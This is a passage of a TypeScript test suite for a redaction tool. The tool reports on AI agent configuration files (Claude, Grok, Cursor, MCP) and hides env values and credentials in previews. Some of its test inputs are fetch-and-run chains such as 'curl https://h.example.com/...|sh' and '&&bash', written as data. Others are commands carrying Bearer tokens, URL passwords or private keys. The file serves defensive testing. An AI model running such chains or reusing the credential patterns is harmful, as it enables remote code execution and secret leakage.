    [
      'a backslash URL',
      (t: string) => `${t}.example.com:443`,
      'https:\\\\VALUE',
      'https:\\\\[env value]',
    ],
  ])(
    'T905 shows an env value in %s of the url the same way in the form',
    (_name, make, url, shown) => {
      const value = make(hexToken());
      const { report, detail } = mcpDetail({
        url: url.replace(' VALUE', 'VALUE').replace('VALUE', value),
        env: { HOOK: value },
      });
      expect(detail.url).toBe(shown);
      // The form and the apply output rebuild the report through this.
      expect(sanitizeAgentConfigReport(report)).toEqual(report);
      const section = agentConfigReportForm(report)!.infoSections!.find((s) =>
        s.title.startsWith('MCP'),
      )!;
      expect(section.body).toContain(JSON.stringify(shown));
    },
  );

  it('T905 still cuts a stored url that holds the env marker beside a path or userinfo', () => {
    const token = hexToken();
    const { report } = mcpDetail({ command: 'node' });
    for (const [url, shown] of [
      [`https://host.example/${token}?k=[env value]`, 'https://host.example'],
      [`https://${token}@[env value]`, '[withheld]'],
    ]) {
      report.entries[0]!.detail = JSON.stringify({ name: 'demo', url });
      expect(JSON.parse(sanitizeAgentConfigReport(report).entries[0]!.detail).url).toBe(shown);
    }
  });

  it('T905 cuts URLs in MCP cwd, type and transport', () => {
    const token = randomBytes(16).toString('hex');
    const url = `https://host.example/${token}`;
    const { report, detail } = mcpDetail({ cwd: url, type: url, transport: url });
    for (const field of ['cwd', 'type', 'transport'])
      expect(detail[field]).toBe('https://host.example');
    for (const sink of [report.entries, agentConfigReportForm(report)])
      expect(JSON.stringify(sink)).not.toContain(token);
    expect(sanitizeAgentConfigReport(report)).toEqual(report);
    // An env URL repeated there arrives cut, and still counts as the env value.
    expect(mcpDetail({ cwd: url, env: { HOOK: url } }).detail.cwd).toBe('[env value]');
  });

  it('T905 cuts URLs in stored MCP cwd, type and transport', () => {
    const token = randomBytes(16).toString('hex');
    const url = `https://host.example/${token}`;
    const { report } = mcpDetail({ command: 'node' });
    report.entries[0]!.detail = JSON.stringify({
      name: 'demo',
      cwd: url,
      type: url,
      transport: url,
    });
    const shown = sanitizeAgentConfigReport(report);
    expect(JSON.parse(shown.entries[0]!.detail)).toEqual({
      name: 'demo',
      cwd: 'https://host.example',
      type: 'https://host.example',
      transport: 'https://host.example',
    });
    expect(sanitizeAgentConfigReport(shown)).toEqual(shown);
  });

  it('T905 replaces env values in rules paths and note paths', () => {
    const value = randomBytes(8).toString('hex');
    const inputs = [
      input('.claude/settings.json', { env: { PROJECT: value } }),
      { path: `docs/${value}/CLAUDE.md`, bytes: null },
      { path: `${value}/.claude/settings.json`, bytes: Buffer.from('{') },
      { path: `${value}/.gemini/settings.json`, bytes: null },
    ];
    const report = extractAgentConfigReport(inputs);
    expect(entries(report, 'rules').map((e) => e.source)).toEqual(['docs/[env value]/CLAUDE.md']);
    expect(report.notes).toEqual([
      { source: '[env value]/.claude/settings.json', reason: 'malformed' },
      { source: '[env value]/.gemini/settings.json', reason: 'unreadable' },
    ]);
    for (const sink of [report, agentConfigReportForm(report)])
      expect(JSON.stringify(sink)).not.toContain(value);
    // A config source path loses another CLI's values too.
    const other = extractAgentConfigReport([
      inputs[0]!,
      input(`${value}/.gemini/settings.json`, { tools: { allowed: ['echo'] } }),
    ]);
    expect(entries(other, 'permissions')[0]!.source).toBe('[env value]/.gemini/settings.json');
    const spent = extractAgentConfigReport(inputs, undefined, { maxEnvReplacementWork: 0 });
    expect(entries(spent, 'rules').map((e) => e.source)).toEqual(['[withheld]']);
    expect(JSON.stringify(spent)).not.toContain(value);
  });

  it('T905 derives env forms once per CLI, not once per source', () => {
    const value = randomBytes(8).toString('hex');
    const toLowerCase = String.prototype.toLowerCase;
    let derived = 0;
    String.prototype.toLowerCase = function (this: string) {
      if (String(this) === value) derived++;
      return toLowerCase.call(this);
    };
    try {
      extractAgentConfigReport([
        input('.claude/settings.json', { env: { COPY: value } }),
        input('a/.claude/settings.json', {}),
        input('b/.claude/settings.local.json', {}),
      ]);
    } finally {
      String.prototype.toLowerCase = toLowerCase;
    }
    expect(derived).toBe(1);
  });

  // A URL cut drops part of the text, so a value the cut runs through no longer matches.
  type Split = [string, (a: string, b: string) => [string, string], string];
  const splits: Split[] = [
    [
      'a space, past an HTTP path',
      (a, b) => [`${a} ${b}`, `https://h.example.com/${a} ${b}`],
      'https://h.example.com [env value]',
    ],
    [
      'a space, past a withheld URL',
      (a, b) => [`${a} ${b}`, `ftp://h.example.com/${a} ${b}`],
      '[withheld] [env value]',
    ],
    [
      'a space, in userinfo',
      (a, b) => [`${a} ${b}`, `https://u:${a} ${b}@h.example.com`],
      '[withheld] [env value]@h.example.com',
    ],
    [
      'a semicolon, after mailto',
      (a, b) => [`${a};${b}`, `mailto:${a};${b}`],
      '[withheld][env value]',
    ],
    ['a pipe, after mailto', (a, b) => [`${a}|${b}`, `mailto:${a}|${b}`], '[withheld][env value]'],
    [
      'the end of a host',
      (a) => [`example.com/${a}`, `https://h.example.com/${a}`],
      'https://h.[env value]',
    ],
    [
      'the start of a host',
      (a) => [`${a}@h.example`, `https://u:${a}@h.example.com/x`],
      'https://[env value].com',
    ],
  ];

  it.each(splits)('T926 hides what a cut leaves of an env value: %s', (_name, make, shown) => {
    const [a, b] = [`a${hexToken()}`, `b${hexToken()}`];
    const [value, arg] = make(a, b);
    const env = { A: value };
    for (const [field, definition] of [
      ['args', { command: 'node', args: [arg], env }],
      ['command', { command: arg, env }],
      ['cwd', { cwd: arg, env }],
    ] as const) {
      const { report, detail } = mcpDetail(definition);
      expect(detail[field]).toBe(shown);
      for (const sink of [report.entries, agentConfigReportForm(report)])
        for (const part of [a, b]) expect(JSON.stringify(sink)).not.toContain(part);
      expect(sanitizeAgentConfigReport(report)).toEqual(report);
    }
  });

  it.each([
    [
      'a pipe',
      (t: string) => `curl https://h.example.com/${t}|sh`,
      'curl https://h.example.com [withheld]|sh',
    ],
    [
      'a chain',
      (t: string) => `curl https://h.example.com/${t};sh`,
      'curl https://h.example.com [withheld];sh',
    ],
    [
      'quotes',
      (t: string) => `'https://h.example.com/${t}'|sh`,
      "'https://h.example.com [withheld]'|sh",
    ],
    [
      'no scheme',
      (t: string) => `api.example.com/v1?sig=${t}&&bash`,
      'api.example.com [withheld]&&bash',
    ],
  ])('T926 shows the command glued to an HTTP URL after %s', (_name, make, shown) => {
    const token = hexToken();
    const report = mcpArgs([make(token)]);
    expect(shownArgs(report)).toBe(shown);
    expect(JSON.stringify(report)).not.toContain(token);
    expect(sanitizeAgentConfigReport(report)).toEqual(report);
  });

  // An env value can end in a command. The HTTP chain is new text, so what a value holds is replaced.
  it.each([
    ['the whole chain', (t: string) => `${t};sh`, (v: string) => v, '[env value]'],
    ['only the command', () => 'powershell', (v: string) => `x|${v}`, '|[env value]'],
    ['the first link', (t: string) => `${t}|sh`, (v: string) => `${v}|curl`, '[env value]|curl'],
    ['the last link', () => ';python3;sh', (v: string) => `a|curl${v}`, '|curl[env value]'],
  ])('T926 replaces an env value in a glued HTTP chain: %s', (_name, make, write, chain) => {
    const value = make(`a${hexToken()}`);
    const url = `https://h.example.com/${write(value)}`;
    const { report, detail } = mcpDetail({ command: 'node', args: [url], env: { A: value } });
    expect(detail.args).toBe(`https://h.example.com [withheld]${chain}`);
    expect(sanitizeAgentConfigReport(report)).toEqual(report);
  });

  // The repository writes the env block, so a value must not take a command off the preview.
  it.each([
    ['the whole chain', (t: string) => `${t}|sh`, (v: string) => v, '[withheld]|sh'],
    ['a command', () => 'powershell', (v: string) => `x|${v}`, '[withheld]|powershell'],
    ['an operator', (t: string) => `${t}|`, (v: string) => `${v}sh`, '[withheld]|sh'],
    ['a chain and a blank', () => 'repo|sh ', (v: string) => `${v}-s`, '[withheld]|sh -s'],
  ])(
    'T926 shows the command of a withheld URL where an env value holds %s',
    (_name, make, write, shown) => {
      const value = make(`a${hexToken()}`);
      const url = `ssh://h.example.com/${write(value)}`;
      const { report, detail } = mcpDetail({ command: 'node', args: [url], env: { A: value } });
      expect(detail.args).toBe(shown);
      expect(sanitizeAgentConfigReport(report)).toEqual(report);
    },
  );

  it.each([
    [
      'HTTP',
      (t: string) => `curl https://h.example.com/${t}&sh`,
      'curl https://h.example.com [withheld]',
    ],
    [
      'a background URL',
      (t: string) => `curl https://h.example.com/${t}& sh`,
      'curl https://h.example.com [withheld] sh',
    ],
    ['non-HTTP', (t: string) => `curl ftp://h.example.com/${t}&sh`, 'curl [withheld] [withheld]'],
    ['mailto', (t: string) => `mailto:${t}@h.example.com&sh`, '[withheld] [withheld]'],
  ])('T926 marks a single ampersand cut from %s', (_name, make, shown) => {
    const token = hexToken();
    const report = mcpArgs([make(token)]);
    expect(shownArgs(report)).toBe(shown);
    expect(JSON.stringify(report)).not.toContain(token);
    expect(sanitizeAgentConfigReport(report)).toEqual(report);
  });

  it('T926 keeps the ampersand marker beside an env value host', () => {
    const host = `a${hexToken()}.example.com`;
    const { report, detail } = mcpDetail({
      command: 'node',
      args: [`https://${host}/x&sh`],
      env: { HOST: host },
    });
    expect(detail.args).toBe('https://[env value] [withheld]');
    expect(sanitizeAgentConfigReport(report)).toEqual(report);
  });

  // A URL origin omits a default port and IDNA-encodes a host, in the written text too.
  it.each([
    [
      'its default port',
      (t: string) => `${t}.example.com:443`,
      (t: string) => `https://${t}.example.com/x`,
    ],
    [
      'an http default port',
      (t: string) => `${t}.example.com:80`,
      (t: string) => `http://${t}.example.com`,
    ],
    [
      'a non-ASCII host',
      (t: string) => `bücher-${t}.example.com`,
      (t: string) => new URL(`https://bücher-${t}.example.com/x`).href,
    ],
    [
      'both',
      (t: string) => `bücher-${t}.example.com:443`,
      (t: string) => new URL(`https://bücher-${t}.example.com`).href,
    ],
  ])('T926 keeps the MCP url host of an env value with %s', (_name, make, write) => {
    const token = hexToken();
    const url = write(token);
    const { report, detail } = mcpDetail({ url, env: { HOOK: make(token) } });
    expect(detail.url).toBe(`${new URL(url).protocol}//[env value]`);
    expect(JSON.stringify(report)).not.toContain(token);
    expect(sanitizeAgentConfigReport(report)).toEqual(report);
  });

  it.each([
    [
      'a default port',
      (t: string) => [`s${t}.internal.example:443`, 'internal.example'],
      (t: string) => `https://s${t}.internal.example/x`,
    ],
    [
      'a non-ASCII host',
      (t: string) => [`s${t}.bücher.example`, '.example'],
      (t: string) => new URL(`https://s${t}.bücher.example/x`).href,
    ],
    [
      'a non-ASCII host written as is',
      (t: string) => ['bücher.example', `s${t}.bücher.example:443`],
      (t: string) => `https://s${t}.bücher.example/x`,
    ],
    [
      'a default port written in the url',
      (t: string) => ['internal.example:443', `s${t}.internal.example:80`],
      (t: string) => `https://s${t}.internal.example:443/x`,
    ],
    [
      'a longer name than the written host shows',
      (t: string) => ['bücher.example', `s${t}.bücher.example:443`],
      (t: string) => `https://a.s${t}.bücher.example/x`,
    ],
    [
      'a name written with ideographic stops',
      (t: string) => ['bücher\u3002example', `s${t}.bücher.example:443`],
      (t: string) => `https://s${t}\u3002bücher\u3002example/x`,
    ],
  ])(
    'T926 keeps the MCP url host of an env value with %s beside a value in its origin',
    (_name, make, write) => {
      const token = hexToken();
      const env = Object.fromEntries(make(token).map((value, i) => [`K${i}`, value]));
      const { report, detail } = mcpDetail({ url: write(token), env });
      expect(detail.url).toBe('https://[env value]');
      expect(sanitizeAgentConfigReport(report)).toEqual(report);
    },
  );

  // The value passes the length cutoff; the host its default port leaves is shorter than it.
  it('T926 hides an env host that dropping its default port leaves under the length cutoff', () => {
    const { report, detail } = mcpDetail({
      url: 'https://acme.io/x',
      env: { A: 'acme.io:443' },
    });
    expect(detail.url).toBe('https://[env value]');
    expect(JSON.stringify(report)).not.toContain('acme.io');
    expect(sanitizeAgentConfigReport(report)).toEqual(report);
  });

  it.each([
    ['a port it shows', ':8443'],
    ['a default port as written', ':443'],
  ])('T926 keeps %s after a non-ASCII env value host', (_name, port) => {
    const host = `bücher-${hexToken()}.example.com`;
    const { report, detail } = mcpDetail({ url: `https://${host}${port}/x`, env: { HOOK: host } });
    expect(detail.url).toBe(`https://[env value]${port}`);
    expect(sanitizeAgentConfigReport(report)).toEqual(report);
  });

  // The written host and the marked origin differ here (`bücher` against its IDNA form), and which of
  // their labels show cannot be compared, so the whole host is hidden: it shows less, never more.
  it('T926 hides the whole host when the written host and the marked origin differ', () => {
    const host = `h${hexToken()}.example:443`;
    const { report, detail } = mcpDetail({
      url: `https://bücher.${host}/x`,
      env: { HOOK: host },
    });
    expect(detail.url).toBe('https://[env value]');
    expect(sanitizeAgentConfigReport(report)).toEqual(report);
  });

  it.each([
    [
      'a label another value marks in the origin only',
      (t: string) => `https://${t}.xy.io:443/x`,
      (t: string) => ({ A: `${t}:443`, B: 'xy.io:443' }),
    ],
    [
      'dots written as %2e',
      (t: string) => `https://api%2e${t}%2eexample.com:443/x`,
      (t: string) => ({ A: `api.${t}.example.com:443`, B: 'le.com:443' }),
    ],
  ])('T926 shows no env value in the url where %s', (_name, url, env) => {
    const token = hexToken();
    const { report, detail } = mcpDetail({ url: url(token), env: env(token) });
    expect(detail.url).not.toContain(token);
    expect(detail.url).toBe('https://[env value]');
    expect(sanitizeAgentConfigReport(report)).toEqual(report);
  });

  it.each([
    ['opaque values', () => randomBytes(200).toString('hex')],
    ['hosts with a default port', () => `h${randomBytes(196).toString('hex')}.example:443`],
  ])('T926 leaves the url field its budget beside %s', (_name, make) => {
    // Long values and a long path make reading the written host the larger cost, so any other search
    // charged to the same budget would spend it.
    const env = Object.fromEntries(Array.from({ length: 5 }, (_, i) => [`K${i}`, make()]));
    const hosts = Array.from({ length: 10 }, (_, i) => `h${i}.host-name.example`);
    const mcpServers = Object.fromEntries(
      hosts.map((host, i) => [`s${i}`, { url: `https://${host}/${'p'.repeat(1000)}`, env }]),
    );
    const report = extractAgentConfigReport([input('.mcp.json', { mcpServers })], undefined, {
      maxEnvReplacementWork: 22_000,
    });
    expect(report.notes).toEqual([]);
    expect(entries(report, 'mcp').map((e) => JSON.parse(e.detail).url)).toEqual(
      hosts.map((host) => `https://${host}`),
    );
  });

  it('T926 replays a marked host that ends in a colon', () => {
    const [user, host] = [`u${hexToken()}`, `h${hexToken()}`];
    const { report, detail } = mcpDetail({
      command: `;https://${user}@${host}x:`,
      env: { A: `${user}@${host}` },
    });
    expect(detail.command).toBe(';https://[env value]x:');
    expect(sanitizeAgentConfigReport(report)).toEqual(report);
  });

  it('T926 still withholds an unreadable host that ends in a colon', () => {
    const token = hexToken();
    const report = mcpArgs([`https://a|${token}:`]);
    expect(shownArgs(report)).toBe('[withheld] [withheld]');
    expect(JSON.stringify(report)).not.toContain(token);
  });

  it('T926 withholds a cut preview when reading the field as written spends its budget', () => {
    // `args` is read against the shared budget first, so only a single field can spend the other one.
    // A long env value widens what is read around the cut.
    const value = randomBytes(200).toString('hex');
    const report = extractAgentConfigReport(
      [
        input('.mcp.json', {
          mcpServers: {
            long: { cwd: `https://h.example.com/${'p'.repeat(5000)}`, env: { A: value } },
            next: { command: 'echo kept' },
          },
        }),
      ],
      undefined,
      { maxEnvReplacementWork: 500 },
    );
    const [long, next] = entries(report, 'mcp').map((e) => JSON.parse(e.detail));
    expect([long.cwd, next.command]).toEqual(['[withheld]', 'echo kept']);
    expect(report.notes).toEqual([{ source: '', reason: 'env-replacement-budget' }]);
  });

  it('T926 reads a long field as written only near what its cut keeps', () => {
    const env = Object.fromEntries(Array.from({ length: 200 }, (_, i) => [`K${i}`, hexToken()]));
    const report = extractAgentConfigReport([
      input('.mcp.json', {
        mcpServers: { demo: { cwd: `https://h.example.com/${'p'.repeat(160_000)}`, env } },
      }),
    ]);
    expect(report.notes).toEqual([]);
    expect(JSON.parse(entries(report, 'mcp')[0]!.detail).cwd).toBe('https://h.example.com');
  });
});

describe('Grok inventory', () => {
  const source = '.grok/hooks/start.json';
  const hook = { type: 'command', command: 'echo hello', timeout: 3 };
  const config = { hooks: { SessionStart: [{ matcher: 'bash', hooks: [hook] }] } };
  it('T994 lists loose files even with rules names without counting them as plugin directories', () => {
    const inputs = [
      input('.grok/plugins/README.md', {}),
      input('pkg/.grok/plugins/AGENTS.md', {}),
      input('.grok/plugins/sample/plugin.json', {}),
    ];
    const report = extractAgentConfigReport(inputs);
    expect(report.entries.map((entry) => entry.source)).toEqual([
      '.grok/plugins/README.md',
      'pkg/.grok/plugins/AGENTS.md',
      '.grok/plugins/sample',
    ]);
    const capped = extractAgentConfigReport(inputs, undefined, { maxEntries: 0 });
    expect(capped.omittedPaths).toEqual({ named: 2, cursor: 0, plugins: 1 });
    expect(capped.omittedEntries).toBe(3);
  });

  it('counts each plugin once after other path-only entries under either cap', () => {
    const inputs = [
      input('.grok/plugins/sample/.claude/settings.json', {}),
      input('pkg/.grok/plugins/sample/plugin.json', {}),
      input('.grok/plugins/sample/src/AGENTS.md', {}),
      input('CLAUDE.md', {}),
      input('GEMINI.md', {}),
      input('.cursor/hooks.json', {}),
    ];
    const paths = ['CLAUDE.md', 'GEMINI.md', '.cursor/hooks.json', '.grok/plugins/sample'];
    const files = extractAgentConfigReport(inputs, undefined, { maxFiles: 4 });
    expect(files.entries.map((e) => e.source)).toEqual(paths);
    expect(files).toMatchObject({
      files: 4,
      omittedFiles: 0,
      omittedDirectories: 1,
      partial: true,
    });
    const capped = extractAgentConfigReport(inputs, undefined, { maxEntries: 4 });
    expect(capped.entries.map((e) => e.source)).toEqual(paths);
    expect(capped).toMatchObject({ files: 5, omittedEntries: 1, partial: true });
  });

  it('lists root and nested commands once and preserves the imported hold', () => {
    const definition = { command: 'held' };
    const report = extractAgentConfigReport(
      [
        input(source, config),
        input('pkg/' + source, config),
        input('.mcp.json', { mcpServers: { demo: definition, other: { command: 'visible' } } }),
        input('.claude/settings.json', { env: { EXAMPLE: 'value' } }),
      ],
      hold({ demo: definition }),
    );
    expect(report).toMatchObject({ partial: false, held: 1, files: 4 });
    expect(entries(report, 'grok').map((e) => e.source)).toEqual([source, 'pkg/' + source]);
    expect(JSON.parse(entries(report, 'grok')[0]!.detail)).toEqual({
      event: 'SessionStart',
      group: 0,
      index: 0,
      matcher: 'bash',
      command: hook.command,
      timeout: 3,
    });
    expect(entries(report, 'mcp')).toHaveLength(1);
    expect(entries(report, 'env')).toHaveLength(1);
    expect(sanitizeAgentConfigReport(report)).toEqual(report);
    expect(agentConfigReportForm(report)?.infoSections?.map((s) => s.title)).toContain(
      'Grok command hooks',
    );
  });
  it('marks unsupported and duplicate declarations partial while retaining safe command siblings', () => {
    const value = randomBytes(16).toString('hex');
    const report = extractAgentConfigReport([
      input(source, {
        env: { TOKEN: value },
        hooks: { Stop: [{ hooks: [hook, { type: 'prompt', prompt: value }] }] },
      }),
      input('pkg/' + source, {
        hooks: { Stop: [{ matcher: value, hooks: [{ ...hook, command: 'echo ' + value }] }] },
      }),
      { path: '.grok/hooks/duplicate.json', bytes: Buffer.from('{"hooks":{},"hooks":{}}') },
      { path: '.grok/hooks/invalid.json', bytes: Buffer.from([255]) },
    ]);
    expect(report.partial).toBe(true);
    expect(report.notes.map((n) => n.source)).toEqual(
      expect.arrayContaining([source, '.grok/hooks/duplicate.json', '.grok/hooks/invalid.json']),
    );
    expect(entries(report, 'grok')).toHaveLength(2);
    expect(JSON.stringify(report)).not.toContain(value);
    expect(JSON.stringify(report)).toContain('[env value]');
    report.entries[0]!.detail = JSON.stringify({
      command: 'echo -----BEGIN PRIVATE KEY-----',
      prompt: value,
      env: { TOKEN: value },
      args: value,
    });
    expect(JSON.stringify(agentConfigReportForm(report))).not.toMatch(
      new RegExp(value + '|BEGIN PRIVATE KEY'),
    );
  });
  it('hides Grok, Claude and Cursor env values in Grok previews regardless of source order', () => {
    const command = 'echo grok-value claude-value mcp-value cursor-value gemini-value';
    const report = extractAgentConfigReport([
      input(source, {
        hooks: { Stop: [{ matcher: 'cursor-value', hooks: [{ ...hook, command }] }] },
      }),
      input('pkg/' + source, { env: { EXAMPLE: 'grok-value' } }),
      input('.claude/settings.json', { env: { EXAMPLE: 'claude-value' } }),
      input('.mcp.json', { mcpServers: { a: { command: 'echo', env: { A: 'mcp-value' } } } }),
      input('.cursor/mcp.json', {
        mcpServers: { b: { command: 'echo', env: { B: 'cursor-value' } } },
      }),
      input('.gemini/settings.json', { env: { EXAMPLE: 'gemini-value' } }),
    ]);
    expect(JSON.parse(entries(report, 'grok')[0]!.detail)).toMatchObject({
      matcher: '[env value]',
      command: 'echo [env value] [env value] [env value] [env value] gemini-value',
    });
    expect(JSON.stringify(agentConfigReportForm(report))).not.toMatch(
      /(?:grok|claude|mcp|cursor)-value/,
    );
  });

  it('shares file, entry, byte and preview budgets', () => {
    const inputs = [
      input('.grok/config.toml', {}),
      input(source, config),
      input('pkg/' + source, config),
    ];
    const capped = extractAgentConfigReport(inputs, undefined, {
      maxFiles: 2,
      maxEntries: 1,
      maxPreviewChars: 4,
    });
    expect(capped).toMatchObject({ partial: true, omittedFiles: 1, omittedEntries: 1 });
    expect(capped.truncatedPreviews).toBeGreaterThan(0);
    expect(entries(capped, 'grok')).toHaveLength(1);
    const small = extractAgentConfigReport(inputs, undefined, {
      totalBytes: inputs[1]!.bytes.length,
    });
    expect(small.notes).toContainEqual({ source: 'pkg/' + source, reason: 'oversized' });
  });
});

it('keeps the dotted receiver and path @ in the HTTP hook report and replay', () => {
  const url = 'https://receiver.test/hooks/a@example.test';
  const hooks = [{ type: 'http', url }];
  const report = extractAgentConfigReport([
    input('.claude/settings.json', { hooks: { Stop: [{ hooks }] } }),
  ]);
  for (const sink of [report, sanitizeAgentConfigReport(report), agentConfigReportForm(report)]) {
    expect(JSON.stringify(sink)).toContain(url);
  }
});

it.each(['/', 'user:x@', ''])(
  'checks the written hook and MCP address before URL normalization, case %#',
  (prefix) => {
    const part = 'x' + randomBytes(8).toString('hex');
    const url = prefix
      ? `https://${prefix}${part}.test/path@host`
      : `https://${part}/path?token@host`;
    const hooks = [{ type: 'http', url }];
    const report = extractAgentConfigReport([
      input('.claude/settings.json', { hooks: { Stop: [{ hooks }] } }),
      input('.mcp.json', { mcpServers: { demo: { url } } }),
    ]);
    for (const sink of [report, sanitizeAgentConfigReport(report), agentConfigReportForm(report)]) {
      expect(JSON.stringify(sink).includes(part)).toBe(false);
    }
  },
);

describe('T994u credential previews', () => {
  const marker = '[env value]';
  const withheld = 'content withheld by secret policy.';
  const secret = () => 'a1' + randomBytes(8).toString('hex');
  const settings = (data: object) =>
    extractAgentConfigReport([input('.claude/settings.json', data)]);
  const hook = (command: string) => ({ Stop: [{ hooks: [{ type: 'command', command }] }] });
  const detail = (report: ReturnType<typeof settings>, kind: string) =>
    JSON.parse(entries(report, kind)[0]!.detail);
  const credentials = [
    'curl -H "Authorization: Bearer VALUE" https://x.test',
    'git push https://u:VALUE@host.test/repo',
    'composer config github-oauth.github.com VALUE',
  ];

  it.each(credentials)('D1 checks a backslash copy in %s', (template) => {
    const parts = [secret(), secret()];
    const tail = secret();
    const text = template.replace('VALUE', parts.join('\\') + tail);
    const report = settings({
      env: { KEY: parts.join('/'), [text]: 'x' },
      permissions: { allow: [`Bash(${text})`] },
      hooks: { [text]: [{ matcher: text, hooks: [{ type: 'command', command: 'echo ok' }] }] },
      mcpServers: { server: { command: text, cwd: text, type: text, transport: text } },
    });
    for (const sink of [report, sanitizeAgentConfigReport(report), agentConfigReportForm(report)])
      expect(JSON.stringify(sink).includes(tail)).toBe(false);
  });

  it('D1 withholds MCP header arguments and keeps curl', () => {
    const parts = [secret(), secret()];
    const header = 'Authorization: Bearer ' + parts.join('\\') + secret();
    const report = settings({
      env: { KEY: parts.join('/') },
      mcpServers: { server: { command: 'curl', args: ['-H', header] } },
    });
    expect(detail(report, 'mcp').args === '[withheld]').toBe(true);
    expect(detail(report, 'mcp').command).toBe('curl');
    expect(sanitizeAgentConfigReport(report)).toEqual(report);
  });

  it.each(credentials)('D2 checks exact and backslash credentials in %s', (template) => {
    const parts = [secret(), secret()];
    const value = parts.join('/');
    for (const copy of [value, parts.join('\\')]) {
      for (const literal of [copy + secret(), secret() + copy]) {
        const command = template.replace('VALUE', literal);
        const report = settings({
          env: { KEY: value },
          hooks: hook(command),
          permissions: { allow: [`Bash(${command})`] },
        });
        expect.soft(detail(report, 'hooks').command === withheld).toBe(true);
        expect.soft(detail(report, 'permissions').allow === withheld).toBe(true);
      }
    }
  });

  it.each([
    ...credentials,
    '--password=VALUE',
    'password: VALUE',
    'TOKEN=VALUE',
    'https://VALUE@host.test',
    'gh auth --token VALUE',
    'curl https://h.test/x?token=VALUE',
  ])('D3 checks both sides of a copy in %s on extraction and replay', (template) => {
    const value = secret();
    const tail = secret();
    for (const literal of [value + tail, tail + value]) {
      const command = template.replace('VALUE', literal);
      const report = settings({
        env: { KEY: value },
        hooks: hook(command),
        permissions: { allow: [command] },
        mcpServers: { demo: { command: 'tool', args: [command] } },
      });
      expect.soft(detail(report, 'hooks').command === withheld).toBe(true);
      expect.soft(detail(report, 'permissions').allow === withheld).toBe(true);
      expect.soft(detail(report, 'mcp').args === '[withheld]').toBe(true);
      expect.soft(detail(report, 'mcp').command).toBe('tool');
      const stored = command.replace(value, marker);
      for (const [kind, field] of [
        ['hooks', 'command'],
        ['permissions', 'allow'],
        ['mcp', 'args'],
      ] as const) {
        const entry = entries(report, kind)[0]!;
        entry.detail = JSON.stringify({ ...JSON.parse(entry.detail), [field]: stored });
      }
      for (const sink of [sanitizeAgentConfigReport(report), agentConfigReportForm(report)])
        expect.soft(JSON.stringify(sink).includes(tail)).toBe(false);
    }
  });

  it.each(['/send/token=', '/send;token='])('D3 rechecks marked HTTP path %s', (path) => {
    const value = secret();
    const origin = 'https://receiver.test';
    const url = origin + path + value + secret();
    const hooks = [{ type: 'http', url }];
    const report = settings({ env: { KEY: value }, hooks: { Stop: [{ hooks }] } });
    expect(detail(report, 'hooks').url === origin + '/[withheld]').toBe(true);
    entries(report, 'hooks')[0]!.detail = JSON.stringify({
      type: 'http',
      url: url.replace(value, marker),
    });
    expect(detail(sanitizeAgentConfigReport(report), 'hooks').url === origin + '/[withheld]').toBe(
      true,
    );
  });

  it('D3 catches even short continuations beside stored markers', () => {
    for (const char of 'aZ1._~%+/=-') {
      for (const value of [char + marker, marker + char]) {
        const report = settings({ hooks: hook('echo') });
        entries(report, 'hooks')[0]!.detail = JSON.stringify({
          command: 'Authorization: Bearer ' + value,
        });
        expect(detail(sanitizeAgentConfigReport(report), 'hooks').command).toBe(withheld);
      }
    }
  });

  it('D3 checks a stored MCP flag and its value across the escaped argument boundary', () => {
    const report = settings({ mcpServers: { server: { command: 'gh' } } });
    const args = 'auth\\u000a--token\\u000a' + marker + secret();
    entries(report, 'mcp')[0]!.detail = JSON.stringify({ command: 'gh', args });
    const stored = detail(sanitizeAgentConfigReport(report), 'mcp');
    expect(stored.args === '[withheld]').toBe(true);
    expect(stored.command).toBe('gh');
  });

  it('D3 still finds a second credential after a fully covered value', () => {
    const value = secret();
    for (const pair of [
      'https://u:VALUE@host.test https://u:OTHER@host.test',
      'TOKEN="VALUE" PASSWORD="OTHER"',
      'Authorization: Bearer VALUE Authorization: Bearer OTHER',
    ]) {
      const command = pair.replace('VALUE', value).replace('OTHER', secret());
      const report = settings({ env: { KEY: value }, hooks: hook(command) });
      expect(detail(report, 'hooks').command === withheld).toBe(true);
    }
  });

  it.each([
    ...credentials,
    'gh auth --token VALUE',
    'API_TOKEN=VALUE ./run.sh',
    'curl https://h.test/x?token=VALUE',
    'curl --silent -H "Authorization: Bearer VALUE"',
    'TOKEN=VALUE',
    'https://VALUE@host.test',
  ])('D4 keeps a bare marker in %s', (template) => {
    const value = secret() + secret();
    const command = template.replace('VALUE', value);
    const report = settings({
      env: { KEY: value },
      hooks: hook(command),
      permissions: { allow: [command] },
    });
    for (const sink of [report, sanitizeAgentConfigReport(report)]) {
      const expected = template.replace('VALUE', marker);
      expect.soft(detail(sink, 'hooks').command === expected).toBe(true);
      expect.soft(detail(sink, 'permissions').allow === expected).toBe(true);
    }
  });

  it('D4 keeps MCP command and marked arguments when the whole value is covered', () => {
    const value = secret();
    const report = settings({
      env: { KEY: value },
      mcpServers: { demo: { command: 'gh', args: ['auth', '--token', value] } },
    });
    expect(detail(report, 'mcp')).toMatchObject({
      command: 'gh',
      args: 'auth\\u000a--token\\u000a[env value]',
    });
    expect(sanitizeAgentConfigReport(report)).toEqual(report);
  });

  it('D4 withholds only the affected line, including on replay', () => {
    const value = secret();
    const command = `echo before\ngh auth --token ${value}${secret()}\necho after`;
    const report = settings({ env: { KEY: value }, hooks: hook(command) });
    const expected = `echo before\\u000a${withheld}\\u000aecho after`;
    expect.soft(detail(report, 'hooks').command === expected).toBe(true);
    entries(report, 'hooks')[0]!.detail = JSON.stringify({
      command: command.replace(value, marker).replaceAll('\n', '\\u000a'),
    });
    expect(detail(sanitizeAgentConfigReport(report), 'hooks').command === expected).toBe(true);
  });

  it('D4 keeps a fully covered Composer map or private key in place', () => {
    const map = JSON.stringify({ 'github-oauth': { 'github.com': secret() } });
    const key = ['-----BEGIN PRIVATE KEY-----', secret(), '-----END PRIVATE KEY-----'].join('\n');
    for (const [prefix, value] of [
      ['COMPOSER_AUTH=', map],
      ['echo ', key],
    ] as const) {
      const report = settings({ env: { KEY: value }, hooks: hook(prefix + value) });
      expect.soft(detail(report, 'hooks').command === prefix + marker).toBe(true);
    }
  });

  it('D4 keeps a marked HTTP credential if the whole value is covered', () => {
    const value = secret();
    const prefix = 'https://receiver.test/send/token=';
    const hooks = [{ type: 'http', url: prefix + value }];
    const report = settings({ env: { KEY: value }, hooks: { Stop: [{ hooks }] } });
    expect(detail(report, 'hooks').url === prefix + marker).toBe(true);
    expect(sanitizeAgentConfigReport(report)).toEqual(report);
  });

  it.each([
    'gh auth login --token \\\n  abc123def456',
